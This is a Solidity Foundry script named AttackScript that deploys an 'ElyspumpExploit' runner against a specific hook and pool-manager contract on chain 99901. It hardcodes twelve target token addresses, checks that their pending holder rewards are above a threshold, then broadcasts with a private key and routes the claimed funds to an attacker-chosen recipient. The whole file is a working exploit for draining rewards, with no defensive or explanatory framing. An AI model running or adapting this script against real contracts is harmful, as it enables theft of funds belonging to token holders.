// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Script.sol";
import {ElyspumpRunner, IElysToken, PoolKey} from "../src/ElyspumpExploit.sol";

interface IHookViews {
    function holderPending(address token) external view returns (uint256);
    function buybackPending(address token) external view returns (uint256);
    function keyOf(address token) external view returns (PoolKey memory);
}

contract AttackScript is Script {
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);
    address constant HOOK = 0xe11CaFA5901B0aaB51eB78251488400f9e4320Cc;
    address constant PM = 0x5fb015a49f5b35073f9Ce01C2aDb287A75F89600;
    bytes32 constant HOOK_HASH = 0xe092fe7f04001d4a23e8a3d50b1afbde84ea3abfc2d48da2e96d3cd4f947fee3;
    bytes32 constant PM_HASH = 0xaac49acb10c57097b4926825b0cdf465f3c4037f9b20fe321924d19f89ac5a0c;
    bytes32 constant TOKEN_V2_NATIVE_HASH = 0x750629301c7b5b6c009fedc6ad38e87c809949938f757786bc806a4600dee32c;

    function _tokens() internal pure returns (address[] memory t) {
        t = new address[](12);
        t[0] = 0xe8B8E63ACb8a3BaD459369Ced22920397280F82f; // Miko
        t[1] = 0x34177E03347b27e6B5ba9B9F0d73e64eEBaa03C4; // mc/acc
        t[2] = 0x1b1322f849C6AE967e79AA242DD90C10f19470A2; // mc/acc
        t[3] = 0xd3A8E0Cc10a94A9151E3A64534680A96c4FE9154; // CZ
        t[4] = 0xDc4df3870c6EffFa4F2F3e78A0D25A7171093B72; // Mlysium
        t[5] = 0x093a2648292FE01FF686b41225409Ad4Dcc577D4; // Kiko
        t[6] = 0x44407B1A8A71dA5C1c4Ade4BaFB2F47227e557eB; // Kiko
        t[7] = 0xecb39067E004B8cB5227424842582F65947e8479; // Mlysium
        t[8] = 0x3152b7b95912FC04ADCD04D157cC31ab32D02d72; // Mlysium
        t[9] = 0x5AbBc689F5236533D00a7e06C2cfdC2796eC54b8; // Mlysium
        t[10] = 0x6757Ae0841EC7679A8f6439f5aa45C9F10Aa79c0; // Mlysium
        t[11] = 0x289133070f08A3E8a2b164edC80148258518db05; // Puff (undistributed()
    }

    function run() external {
        require(block.chainid == 99901, "WRONG_CHAIN: expected Elysium 99901");
        require(HOOK.codehash == HOOK_HASH, "HOOK_CODE_MISMATCH");
        require(PM.codehash == PM_HASH, "PM_CODE_MISMATCH");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address recipient = vm.envAddress("RECIPIENT");
        require(recipient != address(0), "ZERO_RECIPIENT");
        address[] memory tokens = _tokens();
        IHookViews h = IHookViews(HOOK);
        uint256 pendingSum;
        for (uint256 i = 0; i < tokens.length; i++) {
            require(tokens[i].codehash == TOKEN_V2_NATIVE_HASH, "TOKEN_CODE_MISMATCH");
            require(IElysToken(tokens[i]).eligibleSupply() < 1e18, "ALREADY_ELIGIBLE: skip/regenerate targets");
            uint256 p = h.holderPending(tokens[i]) + IElysToken(tokens[i]).undistributed();
            require(p > 250000000000000, "PENDING_TOO_LOW");
            pendingSum += p;
        }
        emit log_named_uint("pending_sum_wei", pendingSum);
        emit log_named_address("recipient", recipient);
        vm.startBroadcast(pk);
        ElyspumpRunner r = new ElyspumpRunner{value: 0.000001 ether}(tokens, HOOK, PM, payable(recipient));
        vm.stopBroadcast();
        emit log_named_address("runner", address(r));
        emit log_named_address("attacker_helper", r.helper());
        emit log_named_uint("claimed_wei", r.claimed());
    }
}
